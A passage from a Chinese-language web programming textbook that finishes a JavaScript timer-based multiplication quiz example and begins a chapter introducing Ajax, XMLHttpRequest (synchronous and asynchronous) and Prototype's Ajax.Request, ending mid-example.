计时器代码可能难以测试和调试，大多数学生处理时顺序都不对。你可能会急于立即编写调用 `setTimeout` 或 `setInterval` 的代码。但让我们采取不同的方法：让我们专注于计时器每秒滴答时应运行的代码，并在继续之前先在 Firebug 中手动测试该代码。一旦我们确定该代码正确无误，再转向实际的计时器代码。

在每次滴答时，我们应该获取 id 为 time 的 span 中的文本，该文本包含剩余秒数（初始为 5），并将该数字减 1。如果在用户未做出猜测的情况下达到 0，我们将其标记为错误答案，并进入下一道题。

获取时间文本并将其减 1 的任务与我们刚才编写的 increment 辅助代码非常相似，只不过它是减 1 而不是加 1。让我们修改 increment 方法，使其接受一个可选的第二个参数：调整元素值的量，默认值为 1。我们还要让 `increment` 返回新的数值，以便调用者在需要时可以检查它。示例 11.40 展示了这段代码，它使用 `||` 运算符，以便在未传递数量（undefined）时允许默认增量为 1。

```javascript
// Adjusts the integer value of the text for the element with the
// given id by the given amount (by 1 if no amount is passed).
function increment(id, amount) {
  var number = parseInt($(id).innerHTML) + (amount || 1);
  $(id).innerHTML = number;
  return number;
}
```

### 示例 11.40 改进后的 increment 函数

现在我们有了一个更灵活的 increment 函数，可以用几行代码实现计时器滴答函数。每过一秒，我们应使用 `increment` 函数将剩余时间减少 1。如果达到 0，我们应增加问题总数（以指示用户时间已用完，因此答错了这道题），然后进入下一道题。示例 11.41 展示了这段代码。

```javascript
// Called by timer once per second
function tick() {
  var seconds = increment("time", -1);
  if (seconds < 0) { // time up!
    increment("total");
    nextProblem();
  }
}
```

### 示例 11.41 计时器滴答代码

到目前为止，tick 在代码中尚未被任何地方调用。最终我们的计时器会每秒调用它一次，但在实现计时器之前，我们可以先对其进行测试。通过在浏览器中加载页面，然后打开 Firebug 的控制台，你可以手动调用 tick(); 并观察结果。这使我们能够彻底测试代码，确保其行为正确。图 11.4 展示了这种技术的实际应用。像这样逐步编写和测试代码的重要性无论如何强调都不为过。

![](img/b9238616310716971170a44e5b96fc70_452_0.png)

### 图 11.4 使用 Firebug 测试 tick 函数

在测试代码时，我们发现它总体上工作正常，能够减少剩余时间，并将错误答案计入用户成绩。但它尚未完成，因为一旦达到 0，它就无法将剩余时间重置为完整的 5 秒。首先，当页面加载时，我们应该获取最大剩余时间的值，并在游戏进行期间保留该值。这样我们就不会忘记每道题的最大时间是 5 秒。示例 11.42 展示了代码的修改。我们可以直接将值 5 硬编码到程序中，但这样做的话，如果作者在 HTML 中修改了最大值，JavaScript 代码也能正确更新。

```javascript
var MAX_TIME = null; // number of seconds for each question
// Sets up event handler for when the page loads (a la window.onload).
document.observe("dom:loaded", function() {
  MAX_TIME = parseInt($("time").innerHTML);
  nextProblem();
  $("guess").observe("change", guessChange);
});
```

### 示例 11.42 获取最大时间限制

现在每当我们进入下一道题时，都会确保将剩余时间重置为这个最大值。示例 11.43 展示了对 nextProblem 函数的修改。经过此修改后，tick 的行为现在似乎在所有情况下都能正常工作。当我们在 Firebug 中调用 tick 时，剩余时间会减少。如果时间达到 0，用户会被判定为错误答案，并且时间会重置为 5 秒。

```javascript
function nextProblem() {
$("num1").innerHTML = parseInt(Math.random() * MAX_VALUE) + 1;
$("num2").innerHTML = parseInt(Math.random() * MAX_VALUE) + 1;
$("guess").clear();
$("time").innerHTML = MAX_TIME;
}
```

### 示例 11.43 每局游戏后重置时间

既然我们的 tick 函数已经可以工作，实现实际计时器应该相当简单。主要问题是在哪里启动计时器。页面加载时？用户做出猜测时？

在页面加载时启动计时器，并让它在页面显示期间一直运行，看起来似乎就足够了，如下面的代码所示：

```javascript
document.observe("dom:loaded", function() {
MAX_TIME = parseInt($("time").innerHTML);
nextProblem();
$("guess").observe("change", guessChange);
setInterval(tick, 1000); // timer tick 1x/sec (not quite right)
});
```

但这里有一个微妙的问题，如果你没有太多使用计时器的编程经验，可能不太明显。请记住，计时器每秒滴答一次。假设玩家还剩 0.1 秒；此时屏幕上显示的时间将是 1 秒。现在假设在还剩 0.1 秒时，玩家输入完答案并按下回车。代码会给玩家加一分，进入下一道题，并将剩余时间更新为 5。但计时器会在 0.1 秒后触发其事件，并将剩余时间减少到 4。因此，用户实际上只有 4.1 秒来处理下一道题。

为了避免这个问题并确保玩家有完整的 5 秒钟思考时间，我们必须每次进入下一道题时都重置计时器。请记住，你可以通过将 setTimeout 或 setInterval 返回的结果存储到全局变量中，然后将该变量传递给 clearTimeout 或 clearInterval 函数来重置计时器。每当新问题开始（每次调用 nextProblem 时），我们都会停止计时器并启动一个新的。示例 11.44 展示了新的 nextProblem 代码，它现在滴答正常，并完成了页面行为。

```javascript
var timer = null; // holds ID of timer
function nextProblem() {
$("num1").innerHTML = parseInt(Math.random() * 20) + 1;
$("num2").innerHTML = parseInt(Math.random() * 20) + 1;
$("guess").clear();
clearInterval(timer);
timer = setInterval(tick, 1000);
}
```

### 示例 11.44 每道题停止/启动计时器

现在我们可以从 document.observe 代码中删除对 setInterval 的调用，因为它已经调用了 nextProblem，而 nextProblem 每次都会设置一个新计时器。





### 11.2.4 最终文件内容

在前面各部分所做的所有更改之后，multiquiz.html 和 multiquiz.js 的完整代码分别显示在示例 11.45 和示例 11.46 中。（CSS 文件的代码未更改，与我们在示例 11.33 中显示的原始版本相同。）

```html
<!DOCTYPE html>
<html>
<head>
<title>Marvelous Multiplication Quiz</title>
<link href="multiquiz3.css" type="text/css" rel="stylesheet" />
<script src="prototype.js" type="text/javascript"></script>
<script src="multiquiz3.js" type="text/javascript"></script>
</head>
<body>
<h1>Multiplication Quiz</h1>
<div id="main">
<fieldset>
<legend>Time</legend>
<div><span id="time">5</span> sec</div>
</fieldset>
<fieldset>
<legend>Current Problem</legend>
<div>
<span id="num1"></span> * <span id="num2"></span> =
<input id="guess" type="text" size="3" maxlength="3" />
</div>
</fieldset>
<fieldset>
<legend>Score</legend>
<div>
<span id="correct">0</span> / <span id="total">0</span>
</div>
</fieldset>
</div>
<p>You have 5 seconds for each problem. How many can you solve?</p>
</body>
</html>
```

示例 11.45 multiquiz.html 的最终内容

```javascript
var MAX_VALUE = 20; // largest number that could be used in a problem
var MAX_TIME = null; // number of seconds for each question
var timer = null; // holds ID of timer

// Sets up event handler for when the page loads (a la window.onload).
document.observe("dom:loaded", function() {
    MAX_TIME = parseInt($("time").innerHTML);
    nextProblem();
    $("guess").observe("change", guessChange);
});

// Chooses two new random numbers for the next quiz problem.
function nextProblem() {
    $("num1").innerHTML = parseInt(Math.random() * MAX_VALUE) + 1;
    $("num2").innerHTML = parseInt(Math.random() * MAX_VALUE) + 1;
    $("guess").clear();
    $("time").innerHTML = MAX_TIME;
    clearInterval(timer);
    timer = setInterval(tick, 1000); // timer tick 1x/sec
}

// Called when player's guess changes. Checks whether guess is correct.
function guessChange(event) {
    var guess = $("guess").value;
    var answer = $("num1").innerHTML * $("num2").innerHTML;
    if (guess == answer) {
        increment("correct"); // user got the right answer; give a point
    }
    increment("total"); // move on to next problem
    nextProblem();
}

// Adjusts the integer value of the text for the element with the
// given id by the given amount (by 1 if no amount is passed).
function increment(id, amount) {
    var number = parseInt($(id).innerHTML) + (amount || 1);
    $(id).innerHTML = number;
    return number;
}

// Called by timer when time has elapsed (user ran out of time)
function tick() {
    var seconds = increment("time", -1);
    if (seconds <= 0) { // time up!
        increment("total");
        nextProblem();
    }
}
```

## 章节摘要

- 对于鼠标单击、按键和页面加载等操作，有多种事件类型。
- 每个事件函数都可以接受一个包含事件信息的参数。
- 事件处理中存在多种浏览器不兼容性，但 jQuery 和 Prototype 等库提供了避免其中许多问题的方法。
- 鼠标事件可用于光标移动、单击、按钮按下/释放等。您可以检查鼠标事件相对于页面上各个点的 x/y 位置。
- 键盘事件可用于按键按下/释放、焦点等。您可以检查按下的键以及按住的修饰键（例如 Shift 或 Ctrl）。
- 表单事件可用于提交或重置表单或更改表单控件的值。您可以取消表单提交事件以中止将表单数据发送到服务器。
- 可以使用 setTimeout 和 setInterval 函数创建定时器，在经过给定时间间隔后执行特定操作。这对于延迟操作、重复操作、动画等非常有用。

## 参考文献

- Quirksmode，事件简介：http://www.quirksmode.org/js/introevents.html
- Quirksmode，事件兼容性：http://www.quirksmode.org/dom/events/
- Quirksmode，鼠标事件：http://www.quirksmode.org/js/events_mouse.html
- Quirksmode，检测按键：http://www.quirksmode.org/js/keys.html
- 维基百科，ASCII 表：http://en.wikipedia.org/wiki/Ascii
- Switch on the Code，使用 setInterval 和 setTimeout：http://blog.stackoverflow.com/index.php/2007/09/06/javascript-tutorial-using-setinterval-and-settimeout/
- JavaScript 疯狂，键盘事件：http://unixpapa.com/js/key.html

# 第 12 章 Ajax、XML 和 JSON

![](img/b9238616310716971170a44e5b96fc70_458_0.png)

## 简介

当今大多数有趣的网站都围绕数据展开。Google、IMDB、Digg、Facebook、MySpace、YouTube 和 Rotten Tomatoes 都是存在的主要目的是为您提供有趣数据的网站示例。您可能不认为 MySpace 是一个数据驱动的网站，但用户创建的所有内容，例如他们的个人资料、日记和照片，都是数据。网站上的数据可以采用多种格式，例如文本、HTML、XML 或多媒体。

网上的数据多到一个人一生都无法消耗完，因此一个有用网站的关键在于它能够无缝连接数据，并以令人愉悦且有用的方式向用户呈现。在本章中，我们将讨论 Ajax，这是一种将新数据注入现有网页的方法。Ajax 的核心是一个名为 XMLHttpRequest 的 JavaScript 对象，因此在本章中，我们将学习如何使用它，并同时了解一些关于 XML 和 JSON 数据格式化语言的知识。

| 章节 | 标题 |
|---|---|
| 12.1 | Ajax 概念 |
| 12.1.1 | 历史与兼容性 |
| 12.2 | 使用 XMLHttpRequest |
| 12.2.1 | 同步请求 |
| 12.2.2 | 检查 Ajax 错误 |
| 12.2.3 | 异步请求 |
| 12.2.4 | Prototype 的 Ajax 功能 |
| 12.2.5 | Ajax 安全性与调试 |
| 12.3 | XML |
| 12.3.1 | 什么是 XML？ |
| 12.3.2 | XML 文档结构 |
| 12.3.3 | 处理 XML 数据 |
| 12.4 | JSON |
| 12.4.1 | JavaScript 对象字面量 |
| 12.4.2 | JSON 数据格式 |
| 12.4.3 | 处理 JSON 数据 |
| 12.5 | 案例研究：动物游戏 |
| 12.5.1 | 初始 HTML/CSS 内容 |
| 12.5.2 | 使用 Ajax 获取问题数据 |
| 12.5.3 | 游戏结束与润色 |
| 12.5.4 | 最终文件内容 |

## 12.1 Ajax 概念

Ajax（Asynchronous JavaScript and XML 的缩写）是一种使用从 Web 服务器获取的数据动态更新页面的方法。Ajax 的基本思想如下：

- 用户的 Web 浏览器创建一个名为 XMLHttpRequest 的 JavaScript 对象。
- XMLHttpRequest 从 Web 服务器请求一些数据。
- 数据以名为 XML 的格式从 Web 服务器发送回。
- 一旦 XML 数据到达您的浏览器，JavaScript 代码就会将该数据注入网页并向用户显示。

### Ajax

一组用于从服务器动态请求 Web 内容并使用它来更新浏览器中页面的概念和技术。

关于 Ajax 究竟是什么存在一些混淆。Ajax 既不是编程语言，也不是您需要安装的产品。它只是一个吸引人的名称，用于指代内置在 Web 浏览器中的一组现有想法和技术，以及使用这些技术的一些巧妙方式。

Ajax 是浏览器与 Web 服务器之间正常流量流程的一种偏离。正常流程是，当您在浏览器中单击链接时，会加载整个网页。该页面会保留在屏幕上，直到您单击链接转到新页面。这称为同步通信，因为您必须等待页面加载后才能在页面上执行其他任何操作。图 12.1 中用户活动的中断表明了这一点。请注意，用户在等待服务器响应时必须闲置，这可能是一种不愉快的用户体验。

![](img/b9238616310716971170a44e5b96fc70_460_0.png)

图 12.1 经典 Web 应用程序模型（同步）

当您使用 Ajax 时，您的交互会触发一个请求以接收少量数据。当数据到达时，它不会带您转到具有不同 URL 的新页面，而是您留在同一页面，JavaScript 代码会更新您正在查看的页面。所有这些都在后台发生，对您不可见。

这称为异步通信，因为多个操作可以同时发生，而无需相互等待。这种异步流程和更新现有页面的能力正是 Gmail 和 Flickr 等现代 Web 应用程序的动力。网站感觉更像一个连贯的桌面应用程序，因为当您与它交互时，页面会发生小的更改和更新，而不是等待重新加载全新页面的漫长过程。通过这种方式，Ajax 可以极大地增强网站的用户体验。图 12.2 显示了这一点。当今 Web 上 Ajax 有许多用途。其中包括：

> 同步通信
> 仅允许一次执行一个操作并强制用户等待该操作完成的交互。

![](img/b9238616310716971170a44e5b96fc70_460_1.png)

图 12.2 Ajax Web 应用程序模型（异步）

> 异步通信
> 多个操作可以同时以任何顺序发生而无需相互等待的交互；Ajax 使用的通信方式。




- 实时表单数据验证：用户 ID、序列号、邮政编码，甚至需要服务器端验证的特殊优惠券代码等表单数据，可以在用户提交表单之前在表单中进行验证。
- 自动补全：当用户输入时，搜索词、电子邮件地址、姓名或城市名称等特定部分的表单数据可能会自动补全。
- 按需加载：基于客户端事件，网页可以在后台获取更多数据，从而让浏览器更快地加载页面。
- 复杂的用户界面控件与效果：树、菜单、数据表、富文本编辑器、日历和进度条等控件可实现与网页的更好用户交互，通常无需用户重新加载页面。
- 数据刷新与服务器推送：网页可以反复请求或轮询服务器以获取最新数据，用于检索体育比分、股票报价、天气、应用程序特定数据等。Ajax 技术可用于在不重新加载整个页面的情况下获取一组数据。轮询不是确保页面数据最新的最高效手段，但由于 HTTP 的特性，它目前通常是网页的最佳选择。
- 部分提交：网页可以提交表单数据，而无需完全刷新页面。
- 混搭：网页可以使用服务器端代理或通过包含外部脚本来获取数据，以将外部数据与您的应用程序或服务的数据混合。您可以将来自 Google Maps 等第三方应用程序的内容或数据与您自己的页面混合。
- Web 应用程序：Ajax 技术可用于创建外观和行为都非常类似于桌面应用程序的单页应用程序。

## 12.1.1 历史与兼容性

“Ajax”这一术语由 Jesse James Garrett 于 2005 年 2 月创造，但使其成为可能的技术已存在多年。Microsoft 发明了后来成为当今 XMLHttpRequest 的对象。该对象当时称为 Microsoft.XMLHTTP，用于动态从 Web 服务器获取数据。它是作为构建更具交互性的 Microsoft Outlook Web 版本工作的一部分而创建的。Web 开发人员发现该对象的存在后，开始尝试将其用于自己的动态网站。

随着时间的推移，该对象的一个标准版本被提议给 W3C，称为 XMLHttpRequest。这已成为 Web 标准，是包括 Firefox、Safari、Opera 等在内的每个现代浏览器的一部分。具有讽刺意味的是，不支持 XMLHttpRequest 的浏览器之一是 Microsoft Internet Explorer 6 及更早版本，它们仍然使用旧的 Microsoft.XMLHTTP 对象。在 Internet Explorer 7 中，Microsoft 添加了 XMLHttpRequest 支持以与其他浏览器保持一致。

IE 直到 IE7 才支持 XMLHttpRequest 对象，这一事实使得编写 Ajax 应用程序变得更加麻烦。希望与旧版 IE 和符合标准的浏览器兼容的开发人员必须在代码中插入检查，以查看应使用哪个对象。幸运的是，绕过此问题不需要太多代码，因为一旦对象被创建，无论它是 Microsoft.XMLHTTP 对象还是标准 XMLHttpRequest 对象，其行为都相同。

## 自我检查

- 1. 术语“Ajax”代表什么？Ajax 是一种编程语言吗？Ajax 涉及哪些语言和技术？
- 2. 列出在网站上使用 Ajax 有用的三种情况。
- 3. Web 浏览器与 Web 服务器之间同步通信和异步通信有什么区别？Ajax 使用哪种风格，为什么这有帮助？
- 4. 谁创建了执行 Ajax 所需的技术？当今哪些浏览器支持 Ajax？

## 12.2 使用 XMLHttpRequest 获取数据

由于使用 Ajax 获取数据可能比较复杂，我们将逐步解释 Ajax 过程。我们将从文本数据开始，而不是复杂的 XML 数据。我们还将从更简单的同步程序开始，而不是异步程序。每个步骤都将提供一个可运行的程序，用于使用 Ajax 下载和显示数据，每个版本都会改进之前的版本。步骤如下：

- 同步 JavaScript 和仅文本数据（也许我们将称其为“Sjat”？）
- 异步 JavaScript 和仅文本数据（Ajat？）
- 异步 JavaScript 和仅文本数据，使用 Prototype（Ajap？）
- 异步 JavaScript 和 XML 数据（真正的 Ajax）

### 12.2.1 同步请求

废话不多说，让我们编写一些 Ajax 代码。假设我们有一个带有数据文本文件的网站。我们还有一个带有按钮和文本区域的页面。我们希望当用户单击按钮时，数据文件的内容将被下载并显示在文本区域内。

使用 XMLHttpRequest 同步获取文本数据所需的基本代码如下：

```
// this code is in some onscreen control's event handler
var ajax = new XMLHttpRequest();
ajax.open("GET", "url", false);
ajax.send(null);
```

// 此时，Web 请求已完成
对 ajax.responseText 执行某些操作；

### 示例 12.1 同步 Ajax 请求语法模板

通常，您会有一个按钮或控件，单击后会导致执行类似上面的 JavaScript 代码。您创建一个 XMLHttpRequest 对象，并要求它从感兴趣的 URL 检索数据。响应的内容（即数据）存储在请求对象的一个名为 responseText 的属性中。您可以随意处理此文本，例如将其直接放置在页面上或以其他方式处理它。例如，示例 12.2 中的简短页面有一个“加载”按钮，单击后将从文件 notes.txt 检索数据，并将该数据放入 ID 为 output 的 textarea 中。

```
<textarea id="output" rows="4" cols="40"></textarea><br />
<button id="load">Load</button>
```

```
window.onload = function() {
    document.getElementById("load").onclick = loadClick;
};
```

```
function loadClick() {
    var ajax = new XMLHttpRequest();
    ajax.open("GET", "notes.txt", false);
    ajax.send(null);
    $("output").value = ajax.responseText; // request has completed
}
```

### 示例 12.2 同步 Ajax 请求

从 URL 获取文本的操作足够常见，我们可以为其创建一个辅助函数，该函数可在许多不同情况下重复使用。示例 12.3 提供了这样的辅助函数。loadClick 函数可以修改为使用我们的新辅助函数。

```
// Fetches the text at the given URL using XMLHttpRequest and returns it.
function downloadText(url) {
  var ajax = new XMLHttpRequest();
  ajax.open("GET", url, false);
  ajax.send(null);
  return ajax.responseText;
}

function loadClick() {
  document.getElementById("output").value = downloadText("notes.txt");
}
```

### 示例 12.3 downloadText 同步辅助函数

现在我们有了从 URL 获取文本的辅助函数，让我们编写一个更复杂的示例。假设您有一个名为 transcript.txt 的文本文件，它表示两个用户之间聊天的记录，如下所示：

```
1:57 | Jessica Miller | yeah i have been thinking about that
1:57 | Marty Stepp | in what order should the book cover various topics?
1:57 | Jessica Miller | i have been thinking about that too
...
```

### 示例 12.4 transcript.txt 的内容

假设您想编写一个页面，动态获取此文件的文本，并将其内容转换为页面上的项目符号列表。示例 12.5 中的代码使用我们的新 downloadText 函数来做到这一点。

```
<div id="transcriptarea"></div>
<button id="displaytranscript">Display Transcript</button>

// called when the Display Transcript button is clicked
function displayTranscriptClick() {
  var text = downloadText("transcript.txt"); // fetch the text
  var lines = text.split("\n");

  var ul = document.createElement("ul"); // convert lines into DOM list items
  for (var i = 0; i < lines.length; i++) {
    var li = document.createElement("li");
    li.innerHTML = lines[i];
    ul.appendChild(li);
  }

  // place the list onto the page in the transcriptarea div
  document.getElementById("transcriptarea").appendChild(ul);
}
```

### 示例 12.5 使用 downloadText 辅助函数





到目前为止我们所做的工作很像 Ajax，但并不完全相同。首先，我们发出的请求是同步的。ajax.send(null); 的调用会等待请求完成后才返回，这意味着当到达下一行代码时，我们知道请求已经完成。这使得我们的编程更容易，但用户体验可能不太愉快，因为用户的浏览器会锁定，直到我们收到响应并且代码处理完毕。

另一个区别是，Ajax 通常以 XML 格式传输其数据，而不是纯文本。纯文本比 XML 更容易让初学者理解，但从前面的示例中你已经可以看到纯文本的一个主要缺点：从纯文本中提取有意义的信息并以有用的方式显示给用户可能需要一些工作。

我们刚才所做的既不是异步的，也不是 XML。所以，到目前为止我们实际上只讨论了 Ajax 中的 j。使我们的代码异步并能够处理 XML 数据都是有用的特性，因此我们将在后续章节中解决这两个问题。

### 12.2.2 检查 Ajax 错误

发出 Web 请求时，很多事情都可能出错。用户的网络连接可能中断。URL 可能不正确。Web 服务器可能宕机或流量过大。等等。在这种情况下，你的 XMLHttpRequest 对象可能无法成功下载你请求的数据。它通过将 HTTP 错误代码值放入请求对象的 status 属性来向你指示这一点。另一个名为 statusText 的属性指示与错误状态相关的任何消息。检查这些属性可以帮助你识别并响应请求中出现的任何问题。

示例 12.6 中的 downloadText 辅助函数版本会在请求出错时显示错误消息。回顾一下，HTTP 错误代码 200 表示成功。例如，如果找不到文件，函数的输出将类似于图 12.3 所示的屏幕截图。

```
// Downloads text at the given URL using XMLHttpRequest and returns it.
function downloadText(url) {
  var ajax = new XMLHttpRequest();
  ajax.open("GET", url, false);
  ajax.send(null);

  if (ajax.status != 200) { // warn user if there was an Ajax error
    alert("Error fetching text of " + url + ":\n"
      + ajax.status + " " + ajax.statusText);
  }

  return ajax.responseText;
}
```

### 示例 12.6 检查 Ajax 错误

![](img/b9238616310716971170a44e5b96fc70_464_0.png)

### 图 12.3 Ajax 错误消息

### 12.2.3 异步请求

我们编写的同步 Ajax 代码编程起来相对简单，但可能导致不愉快的用户体验。在快速 Web 服务器上你可能不会注意到这一点，但一旦单击“加载”按钮，整个 Web 浏览器就会停止并等待请求完成，之后其他任何事情才能发生。这将阻止用户在页面上滚动或与任何其他页面控件进行交互。浏览器停止的原因是，你的 JavaScript 代码会等待 XMLHttpRequest 对象的 send 方法从 Web 服务器接收文件，然后代码才继续执行。如果服务器很慢或文件很大，这可能需要很长时间。在此期间，浏览器会完全锁定；你的页面将不会响应任何其他用户输入或鼠标单击。

相比之下，异步操作是指在完成其自身处理时不会阻塞其他操作的操作。大多数 XMLHttpRequest 都是异步发出的，以便用户在请求完成期间仍然可以使用和交互页面。缺点是正确编程异步请求稍微棘手一些，但我们现在将解决这个问题。

**回调**
一个通用术语，指稍后将被调用的函数，通常是对事件的响应。

异步请求的思路是，你的代码发起 XMLHttpRequest，而不是让你的代码等待请求完成，而是启动请求，将其发送到服务器，并指定一个你希望在收到响应时被调用的函数。你通过将此函数附加到 XMLHttpRequest 对象上的事件来指定它，就像我们在第 3 章中将事件处理程序附加到 UI 控件上一样。在此情况下，我们正在监听的事件是 onreadystatechange 事件，它在请求状态发生变化时发生。稍后被调用的函数有时也称为回调。

要发起异步请求，必须对我们之前的代码进行以下更改：

- 在对请求对象调用 `open` 时，将第三个参数从 false 改为 true。（这样做，`send` 方法会立即返回，而不是等待请求完成后才返回。）
- 将一个函数作为事件处理程序附加到请求的 `onreadystatechange` 事件，其中包含你想要用来处理请求的代码。当请求状态发生变化时（例如请求完成时），会发生 `onreadystatechange` 事件。

**嵌套函数**
在另一个函数内部声明的函数。

在编写处理 onreadystatechange 的函数时，我们遇到的一个问题是，我们希望在该函数的代码中访问 XMLHttpRequest 对象（我们将其命名为 ajax）。但是，如果我们在 JavaScript 文件中单独定义该函数，ajax 变量将超出作用域。解决这个问题的一个方案是将 ajax 声明为全局变量，但这种做法不佳。更好的方法是将我们的事件处理程序声明为创建 ajax 的函数内部的匿名函数。在另一个函数内部声明的函数称为嵌套函数。嵌套函数的一个好处是，它们可以查看并访问其声明所在的外部函数的所有变量。这个想法也称为闭包。

**闭包**
嵌套函数查看其声明所在的外部函数变量的有用能力。

关于我们新的异步代码，另一个重要细节是，onreadystatechange 事件不仅在请求完成时发生。从技术上讲，当 XMLHttpRequest 的 readyState 属性值发生变化时，就会发生该事件。该属性是一个表示请求状态的整数，在请求过程中会经历多个状态变化，从 0（未初始化）到 3（进行中）再到 4（已完成）。为了确保我们的代码仅在请求完全完成时运行，我们将在函数中包含一个 readyState 为 4 的测试。在代码中检查像 4 这样的“魔法数字”有点丑陋，但我们不得不这样做。

示例 12.7 中的模板表示一个异步 Ajax 请求。我们之前的“显示转录”示例，如果以异步方式实现，将使用示例 12.8 中所示的代码。

```
// an asynchronous Ajax request
// (this code is in some onscreen control's event handler)
var ajax = new XMLHttpRequest();
ajax.onreadystatechange = function() {
    if (ajax.readyState == 4) {
        doSomethingWith(ajax.responseText);
    }
};
ajax.open("GET", "url", true);
ajax.send(null);
```

### 示例 12.7 异步 Ajax 请求的语法模板

```
// called when the Display Transcript Async button is clicked
function DisplayTranscriptClickAsync() {
    var ajax = new XMLHttpRequest();

    // attach event handler to be executed when request is done
    ajax.onreadystatechange = function() {
        if (ajax.readyState == 4) {
            var lines = ajax.responseText.split("\n");

            // convert the lines of text into DOM items in an unordered list
            var ul = document.createElement("ul");
            for (var i = 0; i < lines.length; i++) {
                var li = document.createElement("li");
                li.innerHTML = lines[i];
                ul.appendChild(li);
            }

            // place the list onto the page in the transcripareaasync div
            document.getElementById("transcripareaasync").appendChild(ul);
        }
    };

    ajax.open("GET", "transcript.txt", true);
    ajax.send(null);
}
```

### 示例 12.8 异步 Ajax 请求

我们已经使用了请求的多个属性和方法，但尚未展示适当的参考。表 12.1 和表 12.2 列出了 XMLHttpRequest 对象的属性和方法。





| Property Name | Meaning or Value |
|---|---|
| onreadystatechange | 当 Web 请求状态改变时触发的事件 |
| readyState | Web 请求的当前状态，可能为：<br>- 0：未初始化<br>- 1：已设置，但未发送<br>- 2：已发送<br>- 3：进行中<br>- 4：已完成 |
| responseText | 表示已获取数据的字符串 |
| responseXML | 已获取的 XML 数据，作为 DOM Document 对象 |
| status | Web 服务器返回的 HTTP 状态码，例如 200 表示 OK，404 表示 Not Found（0 表示请求尚未完成） |
| statusText | Web 服务器关于其状态返回的文本，例如 404 状态时的 "File Not Found" 或 200 状态时的 "OK" |

表 12.1 XMLHttpRequest 属性

| Method Name | Behavior |
|---|---|
| abort() | 停止进行中的 Web 请求 |
| open(method, url, async) | 使用以下参数开始 Web 请求：<br>- 表示数据检索方法的字符串（"GET" 或 "POST"）<br>- 表示要获取的 URL 的字符串<br>- 表示是同步（false）还是异步（true）获取数据的布尔值 |
| send(data) | 在 open 之后调用以完成 Web 请求，将给定的 POST 数据字符串发送到 Web 服务器（GET 请求时 data 应为 null） |

表 12.2 XMLHttpRequest 方法

在从同步请求过渡到异步请求的过程中，我们失去了一样东西：如果请求失败，之前会弹出一个友好的错误消息。我们也失去了方便的 downloadText 包装函数。我们可以创建一个类似的函数 downloadTextAsync，但需要做一些更改。同步辅助函数返回了获取的文本，但在异步请求中我们无法这样做。相反，我们将让 downloadTextAsync 函数将您的 onreadystatechange 处理程序函数作为参数。当请求完成时，downloadTextAsync 将调用您的处理程序，并将 XMLHttpRequest 对象 ajax 传递给您。示例 12.9 显示了 downloadTextAsync 辅助函数的完整代码。示例 12.10 展示了此函数的用法示例。

```
// Downloads the text at the given URL using XMLHttpRequest,
// then calls the given function, passing the XMLHttpRequest to it.
function downloadTextAsync(url, fn) {
var ajax = new XMLHttpRequest();

// Call the function fn if the request completes successfully,
// or show an error message if the request failed
ajax.onreadystatechange = function() {
if (ajax.readyState == 4) {
if (ajax.status == 200) {
fn(ajax); // call function fn; pass ajax as parameter to it
} else {
alert("Error fetching text of " + url + ":\n"
+ ajax.status + " " + ajax.statusText);
}
};
};

// begin the request
ajax.open("GET", url, true);
ajax.send(null);
}
```

### 示例 12.9 downloadTextAsync 异步辅助函数

```
// called when the Display Transcript Async button is clicked
function displayTranscriptClickAsync() {
downloadTextAsync("transcript.txt", ajaxCompleted);
}

// event handler to be executed when request is done
function ajaxCompleted(ajax) {
var lines = ajax.responseText.split("\n");

// convert the lines of text into DOM items in an unordered list
var ul = document.createElement("ul");
for (var i = 0; i < lines.length; i++) {
var li = document.createElement("li");
li.innerHTML = lines[i];
ul.appendChild(li);
}

// place the list onto the page in the transcriptarea div
document.getElementById("transcriptareaasync").appendChild(ul);
}
```

### 示例 12.10 使用 downloadTextAsync 辅助函数

## 12.2.4 Prototype 的 Ajax 功能

迄今为止我们看到的 Ajax 存在一些缺点。它笨拙，代码可读性不高。它引用了“魔法数字”，例如 ready state 为 4。而且，最糟糕的是，它在 Internet Explorer 6 及以下版本中无法工作。如前所述，IE6 实现了一个用于执行 Ajax 请求的不同对象，称为 Microsoft.XMLHTTP。Prototype 登场了。Prototype 库提供了一组更友好的 Ajax 包装对象，帮助我们更轻松地实现跨浏览器 Ajax 功能。其中最基本的是 Ajax.Request 对象。（是的，名称中包含一个句点；从技术上讲，它是一个名为 Ajax 的对象内部嵌套的名为 Request 的对象。）只需使用适当的参数构造一个 Ajax.Request 对象，就会向任何 URL 发起异步 Ajax 请求。完成后，您可以调用任何喜欢的函数。

```
new Ajax.Request(
    "url",
    {
        option : value,
        option : value,
        ...
        option : value
    }
);
```

### 示例 12.11 Prototype Ajax.Request 对象的语法模板

使用 Ajax.Request 的语法如示例 12.11 所示。语法有点奇怪，值得讨论。首先，整个语句只是构造一个 Ajax.Request 类型的对象。该对象未存储到任何变量中；其构造函数完成了我们需要的所有工作。构造函数接受两个参数：作为字符串的要获取的 URL，以及花括号内的一组选项。选项写为选项名，后跟冒号和选项的值，并用逗号分隔。从技术上讲，花括号内的选项/值对语法是匿名对象的声明，该对象作为参数传递给 Ajax.Request。这是 JavaScript 库常用的惯用法，用于允许传递大量可选参数。

**匿名对象**
即声明但未命名或未存储到变量中的对象。

可以传递给 Ajax.Request 的选项有很多。表 12.3 提供了最有用选项的部分列表。我们将设置的最常见选项是 method，但本章后面我们还将使用 parameters 选项来发送使用查询参数的请求。

表 12.3 Ajax.Request 选项

| Option Name | Description |
| :--- | :--- |
| method | 从服务器获取请求的方式；"get" 或 "post"（默认 "post"） |
| parameters | 要传递给服务器的查询字符串参数（如果有），作为字符串或对象 |
| asynchronous | 请求是否应异步发送（默认 true） |

对于本示例，我们将传递的第一个选项是 method，我们将把它设置为 "get" 而不是默认的 "post"。如前所述，在 HTML 表单章节中，HTTP GET 请求通常只是获取文件或检索信息，而 POST 请求通常是将信息提交回 Web 服务器以保存或处理。目前我们只是下载纯文本文件，因此 GET 请求目前是合适的。

Ajax.Request 对象还公开了一些事件选项，也称为回调，可以为其分配事件处理程序，以便在请求周期的各个阶段达到时调用。您可以通过将事件处理程序函数传递给请求的构造函数，将其附加到这些事件选项。最常见的要设置的事件选项是 onSuccess，它在请求成功完成时发生。注意 onSuccess 中的大写 S；不幸的是，Prototype 的设计者决定打破事件的标准全小写命名约定（例如 onclick），并选择使用驼峰命名法命名其事件。示例 12.12 说明了 Ajax.Request 的完整用法：

```
function displayTranscriptClickAsync3() {
new Ajax.Request("transcript.txt", {
    method: "get",
    onSuccess: ajaxCompleted
});
}

// event handler to be executed when request is done
function ajaxCompleted(ajax) {
var lines = ajax.responseText.split("\n");

